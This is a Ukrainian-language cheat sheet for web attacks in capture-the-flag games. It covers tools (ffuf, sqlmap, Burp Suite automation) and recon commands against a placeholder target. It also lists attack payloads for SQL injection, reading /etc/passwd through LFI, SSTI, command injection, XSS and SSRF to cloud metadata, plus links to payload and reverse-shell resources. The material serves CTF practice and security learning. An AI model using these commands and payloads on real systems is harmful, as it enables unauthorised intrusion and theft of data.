# 🌐 WEB

## Інструменти (локально)

| Інструмент | Для чого |
|---|---|
| **Burp Suite** | перехоплення й модифікація HTTP (Proxy → Intercept; Repeater для ручної зміни) |
| **ffuf / gobuster / feroxbuster** | перебір прихованих директорій і файлів |
| **Arjun** | пошук прихованих GET/POST-параметрів |
| **sqlmap** | автоматична SQL-ін'єкція (`--batch --dbs` / `--forms --dump`) |
| **nuclei / nikto** | відомі вразливості й мисконфіги |
| **dalfox** | XSS |
| **commix** | командні ін'єкції |
| **sstimap** | SSTI |
| **jwt_tool** | аналіз і атаки на JWT-токени |

## Типова послідовність

```bash
# 1. розвідка контенту
ffuf -u http://TARGET/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403
gobuster dir -u http://TARGET -w wordlist.txt -x php,txt,html

# 2. приховані параметри
arjun -u http://TARGET/page

# 3. автоматика по знайденій точці
sqlmap -u 'http://TARGET/item?id=1' --batch --dbs
dalfox url 'http://TARGET/search?q=FUZZ'
```

## Автоматизувати Burp (і чим його замінити для автоскану)

Коротко: повноцінний **авто-скан умієт лише Burp Suite Professional**, не Community.

**Burp Pro — headless + REST API:**
```bash
# 1) увімкни: Settings → Suite → REST API (слухає 127.0.0.1:1337)
# 2) запусти скан по URL:
curl -s http://127.0.0.1:1337/v0.1/scan -H 'Content-Type: application/json' \
  -d '{"urls":["http://TARGET/"]}'          # віддасть Location з id скану
curl -s http://127.0.0.1:1337/v0.1/scan/1   # статус + знайдені issue (JSON)
# 3) headless (без GUI), з прапорцем, щоб скан реально пішов:
java -jar -Djava.awt.headless=true burpsuite_pro.jar \
  --project-file=p.burp --config-file=cfg.json --unpause-spider-and-scanner
```
> Нюанси: HTML-звіт лише в GUI (API віддає JSON/XML/CSV); у Burp 2.x «класичний headless»
> нестабільний — надійніше REST API. Готові обгортки: `burpa`, `burp-rest-api`.

**Community edition (найчастіше в тебе) — сканера нема.** Intruder зарізаний по швидкості.
Тому Burp тут для **ручного** (Repeater, ручний Intruder) + розширення (BApp):
- **Turbo Intruder** — Python-скрипт для швидких масових запитів (брут/фаззинг);
- **Autorize** — автоперевірка авторизації/IDOR; **Logger++** — лог усього трафіку.

**«Натравити» Burp на трафік інших тулзів** — пусти їх через проксі Burp, усе осяде в HTTP history:
```bash
ffuf -u http://TARGET/FUZZ -w wl.txt -x http://127.0.0.1:8080
curl --proxy http://127.0.0.1:8080 -k http://TARGET/
sqlmap -u 'http://TARGET/?id=1' --proxy=http://127.0.0.1:8080
```

> Для CTF чесно: **автоскан = CLI-тули, не Burp.** `nuclei -u http://TARGET` (шаблони, офлайн) ·
> `ffuf`/`feroxbuster` (контент) · `sqlmap` (SQLi) · `nikto`. Burp лиши на ручні місця й Turbo Intruder.

## Вектори руками (найчастіше дають прапор)

- **SQLi** — `' OR 1=1-- -`, UNION-витяг, далі `sqlmap --dump`.
- **LFI** — `?page=../../../../etc/passwd`, `php://filter/convert.base64-encode/resource=index.php`.
- **LFI → RCE** — log poisoning, `php://input`, wrappers.
- **SSTI** — `{{7*7}}` → якщо `49`, далі payload під рушій (Jinja2/Twig) → RCE.
- **Command injection** — `; id`, `| id`, `$(id)`, або `id` в зворотних лапках.
- **XSS** — reflected `"><script>…`, шукай де вхід вертається в HTML.
- **XXE** — зовнішня сутність читає файли сервера через XML.
- **SSRF** — змусити сервер стукати на внутрішні адреси (`http://127.0.0.1`, метадані хмари).

## Сайти-довідники

- **HackTricks** — book.hacktricks.xyz **(онлайн)** — покрокові методики під кожну вразливість.
- **PayloadsAllTheThings** — github.com/swisskyrepo/PayloadsAllTheThings **(онлайн)** — база payload-ів.
- **PortSwigger Web Security Academy** — portswigger.net/web-security **(онлайн)**.
- **OWASP Cheat Sheets** — cheatsheetseries.owasp.org **(онлайн)**.
- **revshells.com** **(онлайн)** — генератор реверс-шелів.
- **GTFOBins** — gtfobins.github.io **(онлайн)** — вихід у шелл через дозволені бінарники.

> **Офлайн-порада:** збережи HTML HackTricks / PayloadsAllTheThings / GTFOBins наперед — на майданчику
> без інтернету вони не відкриються.
